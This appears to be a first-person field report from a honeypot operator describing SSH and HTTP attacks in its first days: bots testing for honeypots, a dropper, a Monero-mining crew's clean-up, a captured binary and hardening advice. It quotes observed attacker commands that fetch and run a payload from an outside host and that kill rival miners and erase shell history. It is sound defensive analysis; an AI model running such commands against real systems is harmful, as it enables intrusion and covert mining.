# Field notes: what attacked one honeypot in its first days

In December 2026 I put BeeFlag on a free cloud VM in Frankfurt, with SSH on port 22 and HTTP
on port 80. These are the attacks worth writing down. The first bot arrived about 13 minutes
after the address went live; the first 24 hours brought 6,383 events from 127 addresses in
25 countries.

Addresses and URLs are defanged (`hxxp`, `[.]`). They were hostile when seen; many belong to
hacked machines whose owners know nothing about it. Who is behind a campaign is inferred from
the files and names it leaves, not proven.

## 1. The bot that checks whether you are a honeypot

Five neighbouring addresses in `77.239.124[.]0/24` ran the same script. After logging in, it
does not attack. It runs about 18 checks first:

| Check | What gives a honeypot away |
|---|---|
| log in as `root` with a random password | accepts any password |
| `find / -maxdepth 4 -type f \| wc -l` | file system too small |
| `ls /proc \| grep -E '^[0-9]+$' \| wc -l` | no processes |
| `cat /proc/uptime`, `/proc/net/tcp`, `/proc/net/dev` | empty or static `/proc` |
| `wc -l` on `auth.log` and `.bash_history` | a server nobody uses |
| `for d in /opt/cowrie /opt/kippo …` | well-known honeypots |
| write a marker, read it back in another session | files that do not persist |
| `if`, `for`, `$(…)`, `\|\|` | a shell that does not know shell syntax |

The first version of BeeFlag failed and the bot left. I fixed what it had tested, and it
came back:

| Check | 8 Dec, 17:59 | 9 Dec, 10:52 | 9 Dec, 11:45 |
|---|---|---|---|
| `for d in …; do …; done` | `for: command not found` | correct | correct |
| `nproc` | `128`, on a small VPS | `4` | `4` |
| file kept between sessions | no | yes | yes |
| `printf … \| base64 -d` | not reached | `command not found` | correct |
| `lscpu \| awk '…gsub(…)…'` | not reached | printed all of `lscpu` | correct CPU model |
| **What the bot did** | **left** | **sent its dropper** | **sent its dropper, no errors** |

Once convinced, it ran this:

```sh
curl -sSL hxxp://103.160.59[.]94:28816/<token> -o ~/.sysmonitor
  || wget -qO ~/.sysmonitor ...
  || { exec 3<>/dev/tcp/103.160.59[.]94/28816 ... }   # no curl, no wget: HTTP by hand
chmod +x ~/.sysmonitor && ~/.sysmonitor && history -c && history -w
```

Three ways to download, a file name that looks like a system tool, and a clean-up of the
shell history. BeeFlag never fetches such URLs, so the payload itself was not collected.

**The lesson:** the explicit checks are only half the test. One `command not found` for an
ordinary command during the attack gives a honeypot away just as well.

## 2. The checks get harder

Two days later another client sent a second kind of test: small programs whose answer only a
working shell gets right.

- `$$`, the first field of `/proc/self/stat`, `Pid` and `NSpid` must all be the same number.
  Inside a container they often are not.
- `(v=inner); echo "$v"` must still print `outer`.
- `while IFS=: read -r key value; do case $key in … esac; done < /proc/self/status`
- functions that call functions defined further down, and exit codes passed through
  `sh -c` inside `sh -c`.

BeeFlag answered `case: command not found`. A list of canned answers cannot pass this, so the
shell now has a real parser and interpreter, still without executing anything on the host.
The test suite runs the same scripts in BeeFlag and in real `bash` and `dash` and compares
the output. Replaying the captured checks gave the right answers, so it went live on
13 December.

The bot came back the next day and kept coming, 418 times in three days. Each time it
stopped earlier than before. Its first stage looks for eight ordinary tools (`uname`, `cat`,
`sort`, `wc`…) through a helper that runs `"$@" </dev/null >/dev/null` with no other
arguments. In a real shell an empty `"$@"` disappears. The new interpreter turned it into one
empty argument, so `cat` became `cat ''`, failed, and the bot printed `utility-failed` and
left. The old, cruder shell had passed this stage.

The fix is in the parser. The bot's script and the corner cases of `"$@"` are now in the tests
that compare BeeFlag with `bash` and `dash`. Same lesson as above: one wrong answer is enough,
and the attackers' own scripts are the best regression tests there are.

## 3. A mining crew, probably Diicot

`190.119.63[.]81`, most likely a hacked server used as a relay, guessed its way into 14
service accounts (`gitlab/gitlab`, `hadoop/hadoop`, `oracle/oracle`…). It read the CPU type,
uploaded a binary over `scp` to `/var/tmp/<8 random letters>`, then cleared the ground:

```sh
crontab -r ; chattr -iae ~/.ssh/authorized_keys ; cd /var/tmp
rm -rf /dev/shm/.x /dev/shm/rete* /var/tmp/payload /tmp/.diicot /tmp/kuak
pkill cnrig ; pkill java ; pkill xmrig ; killall xmrig ...
chmod 777 <file> ; ./<file> </dev/null &>/dev/null & disown
history -c ; rm -rf .bash_history ~/.bash_history
```

The names `.diicot`, `kuak` and `cnrig` match public reports on a group known as Diicot or
Mexals, which brute-forces SSH and installs Monero miners. The first thing it does on a new
server is kill everyone else's miner.

I lost the binary: BeeFlag had no `scp` yet. It speaks the real protocol now and keeps every
uploaded file, by hash, for static analysis.

## 4. The first captured binary

On 10 December `69.5.21[.]194` logged in as `root` and uploaded 7.9 MB over SFTP, named `sshd`
inside a hidden folder in `/root`.

- SHA-256 `f016a21e0132c7422ef77e2e0232899d53ec3e8c07c99803e94158c85196623d`
- Its strings suggest a Go program with miner presets (xmrig, nbminer), an SSH library, a
  SOCKS proxy and virtual machine checks, with a second ELF file embedded as base64.

It was never run, here or anywhere else by me, so this describes its strings and not its
behaviour.

## 5. What else they look for

- **GPUs.** The most common bot runs `uname`, `lspci | grep VGA` and `nvidia-smi` within one
  second of logging in, then leaves if there is no NVIDIA card.
- **Crypto nodes.** One network spent two hours trying `solana`, `firedancer`, `jito`,
  `blockscout` and `eigen` as user names, usually with the name as the password.
- **AI tooling.** HTTP requests for `/mcp`, `/api/mcp` and `/sse`, the usual paths of Model
  Context Protocol servers, and SSH logins as `claude` and `codex`. An MCP server open to the
  internet can hand its tools to anyone.
- **Enterprise software.** SAP NetWeaver's `/developmentserver/metadatauploader`
  (CVE-2025-31324) and ScreenConnect installers.

## If you run a server

1. Turn off SSH password logins. Nearly everything above depends on them.
2. Give service accounts no shell. A password equal to the user name was the most common way
   in.
3. A new public address is found within minutes, not days. Lock it down before it goes live.
